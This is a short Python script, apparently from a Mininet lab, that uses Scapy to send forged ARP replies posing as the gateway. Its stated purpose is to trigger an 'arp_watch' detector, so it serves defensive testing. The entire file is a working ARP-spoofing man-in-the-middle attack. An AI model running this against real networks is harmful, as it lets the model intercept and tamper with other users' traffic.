#!/usr/bin/env python3
"""arp_spoof.py - 從 Mininet 節點冒充 gateway 發 ARP（L2 中間人）。觸發 arp_watch。
在節點內執行：mx <attacker> ~/Desktop/myenv/bin/python3 scripts/attack/arp_spoof.py <victim_ip> <gateway_ip> [count]
"""
import sys, time
from scapy.layers.l2 import ARP, Ether
from scapy.sendrecv import sendp
victim = sys.argv[1] if len(sys.argv) > 1 else "192.168.10.11"
gateway = sys.argv[2] if len(sys.argv) > 2 else "192.168.10.1"
count = int(sys.argv[3]) if len(sys.argv) > 3 else 5
print(f"ARP spoof: tell {victim} that {gateway} is me ({count}x)")
# op=2 (reply), psrc=gateway (冒充), 讓 victim 的 ARP 表把 gateway 指向本機 MAC
pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, psrc=gateway, pdst=victim)
for _ in range(count):
    sendp(pkt, verbose=0)
    time.sleep(0.5)
print("done")
